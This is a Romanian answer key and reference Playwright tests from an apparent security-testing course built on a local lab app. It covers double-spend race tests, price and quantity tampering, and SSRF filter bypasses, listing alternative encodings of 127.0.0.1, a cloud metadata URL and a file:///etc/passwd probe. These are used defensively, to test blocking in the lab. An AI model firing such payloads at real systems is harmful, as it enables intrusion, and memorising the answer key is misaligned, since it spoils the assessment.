**Explicație:** A – corect: mașina de stări e impusă pe server (o tranziție nepermisă primește `409`), iar aprobarea e rezervată rolului `admin`, verificată tot acolo (A04:2021, CWE-841, WSTG-BUSL-06). Pe același flux testezi și prețul trimis de client (`unitPrice`/`total` ignorate, prețul vine din catalog: `FP-PLAN-PRO` = 199) și cantitățile 0 sau negative (SECURE acceptă doar întregi 1–100). B și C – greșite: sunt verificări în UI, ocolite cu un `curl` direct. D – greșit: atacatorul nu folosește UI-ul, deci ordinea apelurilor din interfață nu contează.

#### 9.10 Testul de double-spend pe portofel, în ordine (`sec-s7-5`)

**Răspuns corect:**

1. Resetează lab-ul la datele seed și notează soldul inițial (`GET /api/v1/wallet` → `{"balance":100,"currency":"EUR"}`)
2. Pregătește 5 cereri identice `POST /api/v1/wallet/withdraw {"amount":80}` cu același token
3. Trimite-le în paralel (de ex. `Promise.all` într-un test Playwright), nu una după alta
4. Numără răspunsurile `2xx` și citește din nou soldul
5. Compară: în SECURE exact 1 succes, restul `409` „Insufficient funds”, soldul `20`; mai multe succese sau sold negativ = race condition (A04)

**Explicație:** Starea inițială cunoscută (seed) face rezultatul reproductibil. Cererile trimise secvențial nu deschid fereastra de cursă, de aceea paralelismul e esențial: o cerere citește soldul, iar celelalte îl citesc înainte de scriere. Măsori două lucruri: câte cereri au reușit și soldul final. Un singur `200` cu sold `20` nu dovedește nimic dacă n-ai trimis cereri paralele. În VULNERABLE, fiecare cerere așteaptă 150 ms între citire și scriere, așa că în rularea din CI toate cele 5 trec și soldul ajunge la `-300`. 5 cereri sunt un test de concurență, nu un flood DoS. Același tipar se aplică la `POST /api/v1/coupons/redeem` cu `WELCOME50`.

#### 9.11 Ce cereri testează invarianții I1 și I2? (`sec-s7-12`)

**Răspuns corect:** A + B + C + E

**Explicație:** A – încalcă I1: `unitPrice` trimis de client (vulnerabil: comanda costă 1 EUR, iar secure ignoră valoarea și folosește 199 din catalog). B – încalcă I2: o cantitate negativă poate da un total negativ. C – încalcă I2: o cantitate fracționară (secure: `400 quantity must be an integer between 1 and 100`). E – încalcă I1: `total` calculat de client (secure îl recalculează pe server). D – NU încalcă: e cererea legitimă (2 × 49 = 98), adică baseline-ul cu care compari. Celelalte cazuri din tabel: `0`, `101`, `"2"` (șir). Un scanner nu găsește aceste defecte, pentru că nu știe ce promite produsul.

#### 9.12 Unde se deschide fereastra cursei? (`sec-s7-14`)

**Răspuns corect:** Linia 5: `await bank.notify(req.user.id, amount);   // simulated bank call, ~150 ms`

**Explicație:** Linia 5: `await bank.notify(…)` între verificare (linia 4) și scriere (linia 6) cedează controlul timp de ~150 ms. Toate cele 5 cereri trec de verificarea „100 ≥ 80” înainte ca vreuna să scadă soldul. Fix-ul din 6.4: rezervarea atomică înaintea oricărui `await` (sau `UPDATE wallets SET balance = balance - ? WHERE user_id = ? AND balance >= ?` cu verificarea rândurilor modificate, 0 → `409`), apoi apelul la bancă, plus `Idempotency-Key` pentru reîncercări. Linia 2 e un defect separat (lipsa validării: o sumă negativă devine depunere, I7), dar nu deschide cursa. Rezultatul în modul secure: exact un `200`, restul `409 insufficient_funds`.

#### 9.13 Payload-uri SSRF pentru blocklist-ul webhook-ului (`sec-s7-7`)

**Răspuns corect:** A + B + C + D

**Explicație:** A, B, C, D – corecte: sunt aceeași țintă internă scrisă diferit (IPv4, link-local, IPv6, zecimal; parserul WHATWG URL transformă `2130706433` în `127.0.0.1`). Un filtru pe text le ratează, de aceea verificarea se face pe IP-ul rezolvat, nu pe șirul URL (CWE-918). Merită testat și un redirect `302` spre `127.0.0.1` sau un nume DNS care se rezolvă pe loopback. E – greșit: e testul pozitiv. O destinație externă legitimă trebuie să meargă și în SECURE, ca să dovedești că fix-ul nu a stricat funcționalitatea (în lab nu iese nimic în rețea, răspunsul e simulat). În SECURE, A–D primesc `400` „Destination not allowed”. Notă: SSRF e A10:2021, iar în OWASP Top 10:2025 face parte din A01.

#### 9.14 `127.0.0.1` scris ca un singur număr (`sec-s7-10`)

**Variante acceptate:** `2130706433`, `http://2130706433`, `http://2130706433/`

**Explicație:** 2130706433 = 127 × 16 777 216 + 1. `http://2130706433/` ajunge, după parsare, tot la `127.0.0.1`, deci un filtru pe text îl ratează. Alte notații din 7.4: hex `0x7f000001`, forma scurtă `127.1`, `[::1]`, `[::ffff:127.0.0.1]`, `0.0.0.0`, nume DNS (`localtest.me`, `127.0.0.1.nip.io`). Fix-ul corect (7.6): parsezi cu `new URL()`, rezolvi numele o singură dată, clasifici FIECARE IP rezultat, te conectezi la IP-ul verificat și nu urmezi redirect-urile. În modul secure răspunsul e `400 {"error":"ssrf_blocked","message":"Destination not allowed"}`. `0x7f000001` e aceeași adresă, dar în hexazecimal, nu în zecimal.

#### 9.15 Validarea corectă a unei destinații SSRF, în ordine (`sec-s7-13`)

**Răspuns corect:**

1. Parsezi URL-ul cu parserul standard (`new URL()`), nu cu expresii regulate
2. Verifici schema (doar `http`/`https`) și refuzi credențialele în URL (`user:pass@`)
3. Rezolvi numele O SINGURĂ dată și clasifici FIECARE IP rezultat (loopback, privat, link-local, metadata → refuz)
4. Te conectezi la IP-ul deja verificat, fără o nouă rezolvare DNS (anti DNS rebinding)
5. Nu urmezi redirect-urile (sau revalidezi fiecare `Location`) și limitezi mărimea, durata și ce întorci clientului

**Explicație:** Ordinea din 7.6: parsare → schemă/credențiale → rezolvare + clasificare → conectare la IP-ul verificat → fără redirect-uri + limite. Parserul standard normalizează notațiile alternative (`2130706433` → `127.0.0.1`), de aceea vine primul. Dacă rezolvi din nou numele la conectare, un atacator care controlează DNS-ul răspunde „public” la verificare și `127.0.0.1` la conectare (DNS rebinding, un alt TOCTOU). Retestele tale lovesc fiecare verigă: schema (`file:///etc/passwd`), o notație alternativă, un nume DNS (`localtest.me`) și un redirect (`/__lab/redirect?to=`).

### Exercițiile de reflexie – indicații

- **Criptarea parolelor cu AES-256 (Capitolul 2):** criptarea este reversibilă: cine obține cheia (de pe același server, din configurare, de la un angajat) obține **toate** parolele în clar, dintr-odată. Un hash lent cu salt nu are cheie de furat, iar fiecare parolă trebuie atacată separat și scump. Întrebarea imediată: „Unde stă cheia, cine are acces la ea și de ce aplicația are nevoie să citească parolele în clar?” (răspunsul corect este „nu are nevoie”).
- **Rate limit în loc de remediere (Capitolul 6):** cererile simultane ajung în aceeași milisecundă, înainte ca limitatorul să fi numărat vreuna, iar doi utilizatori ai aceluiași cont de firmă au limite separate. Rate limit-ul reduce volumul și zgomotul (util împotriva automatizării și a încercărilor repetate), dar nu face operația atomică; invariantul „sold ≥ 0” se garantează doar în baza de date.
- **Incidentele din Bonus:** Adobe – două conturi cu aceeași parolă (valori identice), câmpul de indiciu afișat/exportat, formatul valorii stocate (fără prefix, lungime multiplu de 8 octeți → cifru pe blocuri); Flexcoin – 5 transferuri simultane din același sold, sold negativ ca alertă automată; ProxyLogon – SSRF pe header-e/cookie-uri care aleg backend-ul, cereri interne tratate ca autentificate, timp de aplicare a patch-urilor. Primele două pot deveni teste în CI; inventarul de patch-uri și reacția la un advisory urgent cer și proces (S8).

### Misiunea practică – soluție de referință

Soluția de referință a testelor (adăugată în depozitul laboratorului, `security-tests/tests/s7/mission-ssrf-logic.spec.ts`):

```typescript
import { test, expect, knownVulnerability, USERS } from '../../lib/fixtures';

// S7 – practical mission (reference solution): extra SSRF encodings, cross-tenant payment,
// no caching of PII, money amounts with more than 2 decimals.
// ⚖️ Only against the local FinPulse lab (projects "secure" :3001 / "vulnerable" :3000).
test.describe('S7 mission · SSRF encodings & business invariants', () => {
  test.beforeEach(async ({ lab }) => lab.reset());

  const encodings = [
    'http://0x7f000001/__lab/info',          // 127.0.0.1 in hex
    'http://127.1/__lab/info',               // short IPv4 form
    'http://0.0.0.0/__lab/info',             // unspecified address
    'http://[::1]/__lab/info',               // IPv6 loopback
    'http://metadata.google.internal/computeMetadata/v1/', // cloud metadata by name
    'http://192.168.0.10/',                  // private network
    'http://user:pass@example.com/',         // credentials in the URL
  ];
  for (const url of encodings) {
    test(`link preview refuses ${url}`, async ({ lab, request, labMode }) => {
      knownVulnerability(labMode, 'A10 SSRF – alternative encodings');
      const r = await request.get(`/api/v1/link-preview?url=${encodeURIComponent(url)}`, { headers: await lab.as(USERS.alice) });
      expect(r.status()).toBe(400);
      expect(await r.json()).toEqual({ error: 'ssrf_blocked', message: 'Destination not allowed' });
    });
  }

  test('an analyst cannot pay an order of another tenant (404)', async ({ lab, request, labMode }) => {
    knownVulnerability(labMode, 'API1 BOLA on /orders/:id/pay');
    const r = await request.post('/api/v1/orders/5002/pay', { headers: await lab.as(USERS.alice) });
    expect(r.status()).toBe(404);
  });

  test('responses with PII are not cacheable (Cache-Control: no-store)', async ({ lab, request, labMode }) => {
    knownVulnerability(labMode, 'A02 PII cacheable');
    const r = await request.get('/api/v1/users/1001', { headers: await lab.as(USERS.alice) });
    expect(r.status()).toBe(200);
    expect(r.headers()['cache-control'] ?? '').toContain('no-store');
  });

  test('a withdrawal with 3 decimals is rejected (400)', async ({ lab, request, labMode }) => {
    knownVulnerability(labMode, 'A04 amount precision not validated');
    const h = await lab.as(USERS.alice);
    const r = await request.post('/api/v1/wallet/withdraw', { headers: h, data: { amount: 10.005 } });
    expect(r.status()).toBe(400);
    expect((await (await request.get('/api/v1/wallet', { headers: h })).json()).balance).toBe(100);
  });
});
```

- Toate cele șapte URL-uri SSRF sunt normalizate de parserul WHATWG (`0x7f000001` și `127.1` devin `127.0.0.1`) sau rezolvate de rezolvitorul fals al laboratorului (`metadata.google.internal` → `169.254.169.254`), deci în modul vulnerabil ajung la ținte interne sau produc `502`, iar testele eșuează „așteptat”; în securizat primesc toate `400 ssrf_blocked`.
- Testul `5002/pay` folosește comanda din seed a Org Beta, aflată în starea `submitted`: în vulnerabil plata reușește (`200`), în securizat `404`.
- Testul de cache trece în securizat pentru că FinPulse securizat trimite `Cache-Control: no-store` pe toate răspunsurile; în vulnerabil header-ul lipsește.
- Testul de precizie: `10.005` nu are cel mult două zecimale, deci securizat răspunde `400` și soldul rămâne `100`; în vulnerabil retragerea trece.
- **Raportul de model** pentru misiune poate fi chiar BOLA pe `POST /orders/5002/pay`: `CVSS:4.0/AV:N/AC:L/AT:N/PR:L/UI:N/VC:N/VI:H/VA:N/SC:N/SI:N/SA:N` → **7.1 High** (o comandă a altui client este marcată plătită, integritate ridicată, fără impact de confidențialitate dacă răspunsul nu ar conține date ale comenzii; aici conține și `tenantId`, deci poți argumenta și `VC:L`).
:::
